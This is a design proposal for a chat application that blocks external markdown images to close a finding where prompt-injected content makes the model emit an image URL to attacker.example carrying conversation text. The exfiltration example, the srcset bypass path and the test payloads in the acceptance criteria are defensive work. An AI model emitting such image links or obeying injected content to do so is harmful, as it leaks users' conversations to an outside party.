## Why

Security finding **F-01**: content an outsider controls (a web page, a mail, an
attached file, a tool result) can make the model emit
`![](https://attacker.example/x.png?d=<conversation text>)`. The chat renders the
message and the browser fetches that image immediately, so the attacker's server
receives whatever the model had in context. Nothing stops it today:

- `MarkdownRenderer` has no `img` policy. Its sanitize schema is `defaultSchema`
  plus MathML (`libs/chat-shared/src/components/MarkdownRenderer/MarkdownRenderer.tsx:275`),
  which keeps `<img src="https://…">` from markdown and from raw HTML, and
  `composeUrlTransform` (`MarkdownRenderer.tsx:324`) only applies react-markdown's
  protocol allowlist, which keeps any `http(s)` URL.
- The host transform `resolveMarkdownUrl` (`apps/chat/src/utils/dial-file.ts:71`)
  rewrites DIAL and project file ids and returns every other URL unchanged.
- The app-shell CSP allows `img-src 'self' data: blob: https:`
  (`apps/chat-api/src/config/csp.ts:188`).
- A second path bypasses `urlTransform` entirely: the default schema keeps
  `<picture><source srcSet="…">`, and react-markdown's URL attribute list
  (`html-url-attributes`) has no `srcSet`, so a raw-HTML `<source srcset>` is
  fetched untouched.

The team decided to ban images from external sources outright, with a deployment
allowlist kept in reserve for the case where a customer legitimately needs one.

## Problem

Any markdown surface that renders model, tool, agent or other third-party text can
leak conversation content to an arbitrary origin through an automatically fetched
image URL, with no user interaction.

## Solution

1. **Same-origin-only images in every markdown surface, by default.**
   `MarkdownRenderer` resolves each image URL after the host rewrite and renders it
   only when it is same-origin with the page (DIAL files become same-origin BFF
   URLs through the existing `urlTransform`). A cross-origin image, including a
   protocol-relative `//host/…` one, is not fetched; a non-interactive placeholder
   with the alt text is rendered instead. `srcSet` is removed from the sanitize
   schema so `<picture><source>` cannot fetch anything.
2. **Host-owned allowlist, injected without the lib learning about it.**
   `@epam/ai-dial-chat-shared` gains a `MarkdownImagePolicyProvider` whose
   `isExternalImageAllowed(url: URL) => boolean` callback is consulted for
   cross-origin images only; without a provider the answer is always `false`.
   Follows the existing lib-provided context precedent
   `libs/chat-shared/src/components/UnsavedChangesProvider/unsaved-changes-context.ts:41`.
   A context (rather than a prop) reaches all ~14 markdown consumers across
   `conversation-messages`, `conversation-stages`, `attachment-canvas`,
   `quotations`, `source-panel`, `catalog`, `projects` and `scheduled-tasks`
   without threading a prop through each lib.
3. **`MARKDOWN_IMAGE_ALLOWED_ORIGINS` in `chat-api`**, empty by default, modelled
   exactly on `ALLOWED_CONNECT_ORIGINS` (`apps/chat-api/src/config/env/server.env.ts:67`,
   registry key `documents.allowedConnectOrigins` at
   `apps/chat-api/src/app-config/config-registry/config-registry.constants.ts:701`,
   mapper at `apps/chat-api/src/app-config/client-config.mapper.ts:288`): same
   origin / `*.` pattern validation, a local-only `security-policy` registry key,
   a `client-config` field, and appended to the CSP `img-src`. `apps/chat` mounts
   the provider with a matcher built from that field, reusing
   `matchesAllowedOrigin` (`apps/chat/src/utils/overlay-origin.ts:26`) and the
   origin normalization now inside `usePdfPreviewLoader`
   (`apps/chat/src/hooks/attachment/usePdfPreviewLoader.ts:10`).

### Library isolation

The lib knows only "same-origin with `window.location`" and an injected boolean
callback. The env var, the client-config field, origin pattern matching and the
translated placeholder label stay in `apps/chat-api` and `apps/chat`; the label
reaches the lib through the provider's `labels` (English default in the lib).

## Alternatives considered

| Option | Verdict |
| --- | --- |
| **A. Frontend same-origin policy + env allowlist (chosen)** | Closes the leak at the only place that sees every markdown image, works for raw HTML too, no new server surface. |
| B. Drop `https:` from CSP `img-src` only | Rejected as the main fix: absolute catalog/model `icon_url` values are rendered as-is (`apps/chat/src/utils/icon-path.ts:78`) and the OIDC `picture` claim may be an external URL (`apps/chat/src/hooks/user-profile/useUserProfile.ts:8`), so it breaks existing images and still needs an allowlist. Can follow once those move behind the BFF. |
| C. BFF image proxy | Rejected: the data leaves in the URL itself, so the attacker still receives it when the BFF fetches; adds SSRF risk, size/type limits and caching for no gain against F-01. |
| D. Click-to-load placeholder | Deferred: the team chose a plain ban. The placeholder introduced here is the natural place to add it later. |

## Non-goals

- Links (`[text](https://…)`) stay clickable; a click-driven leak is a separate
  finding.
- No CSP tightening beyond appending allowlisted origins; `https:` stays in
  `img-src` (see option B).
- No change to attachment tiles or catalog/model icons, which do not come from
  markdown.
- Stage markdown does not start rewriting DIAL file ids (it passes no
  `urlTransform` today); its `files/…` images stay relative and same-origin.

## Acceptance criteria

- `![](https://other.example/x.png)`, `![](//other.example/x.png)`,
  raw `<img src="https://other.example/x.png">` and
  `<picture><source srcset="https://other.example/x.png"><img></picture>` in an
  assistant message, a stage, a markdown attachment in the canvas or any other
  `MarkdownRenderer` surface cause **no** network request; each renders the
  placeholder (alt text kept).
- `![](files/{bucket}/a.png)` in a message still renders through
  `/api/v1/files/download?…`.
- With `MARKDOWN_IMAGE_ALLOWED_ORIGINS=https://img.example.com,https://*.cdn.example.com`,
  images from those origins render; `https://cdn.example.com` (bare) and any
  other origin stay blocked; both origins appear in the CSP `img-src`.
- An invalid entry (bare `*`, path, query, credentials, `;`) fails `chat-api`
  startup naming `MARKDOWN_IMAGE_ALLOWED_ORIGINS`.
- The placeholder label is translated in `apps/chat`; the lib default is English.
- `npm run validate:docs`, `npm run validate:specs`, `npm run openapi:check`
  pass.

## What Changes

- `libs/chat-shared`: image policy in `MarkdownRenderer` (URL check + placeholder
  `img` rendering), `srcSet` removed from the sanitize schema, new
  `MarkdownImagePolicyProvider` / `useMarkdownImagePolicy` exports. **Behaviour
  change** for every host of the lib: cross-origin markdown images are no longer
  rendered unless the host allows them.
- `apps/chat-api`: `MARKDOWN_IMAGE_ALLOWED_ORIGINS` env var, registry key
  `markdown.allowedImageOrigins`, `client-config` field
  `markdownImageAllowedOrigins`, origins appended to the app-shell CSP `img-src`.
- `apps/chat`: `AppConfigContext` field, shared origin-normalization util, the
  provider mounted at the app root with translated labels.

## Capabilities

### New Capabilities

- `markdown-external-images`: which image URLs a markdown surface may fetch, the
  blocked-image placeholder, the host-injected allowlist callback, and the
  `MARKDOWN_IMAGE_ALLOWED_ORIGINS` configuration and client-config field.

### Modified Capabilities

- `chat-content-security-policy`: `img-src` additionally lists the configured
  markdown image origins.

## Impact

- **Code:** `libs/chat-shared/src/components/MarkdownRenderer/**`, a new
  provider under `libs/chat-shared/src/components/`, `apps/chat-api/src/config/**`,
  `apps/chat-api/src/app-config/**`, `apps/chat-api/src/main.ts`,
  `apps/chat-api/src/app/static-assets.ts`, `apps/chat/src/context/AppConfigContext.tsx`,
  `apps/chat` root provider stack, `usePdfPreviewLoader`.
- **API:** additive `config.markdownImageAllowedOrigins` in
  `GET /api/v1/client-config`; regenerate `libs/chat-api-client`.
- **i18n:** one new string, the placeholder label (`chat.blockedExternalImage`),
  in `en.json` and `ChatI18nKeys`; the lib default is English.
- **Docs:** `libs/chat-shared/README.md`, `apps/chat-api/README.md`,
  `apps/chat-api/.env.template`, `docs/architecture.md` (CSP paragraph).
- **Scope creep flag:** touches a shared lib used by every markdown surface and
  adds a root-level provider in `apps/chat`.
- **Loading skeleton:** none — no new server-loaded surface; the allowlist rides
  on the already-loaded client config, and until it loads the default (block)
  applies.
- **Rollback / compatibility:** additive server config, default preserves the
  safe behaviour. Reverting the lib commit restores the old rendering; setting the
  env var to `https://*.…` patterns is the per-deployment escape hatch without a
  revert. Not breaking for APIs; visible behaviour change for external markdown
  images (intended).
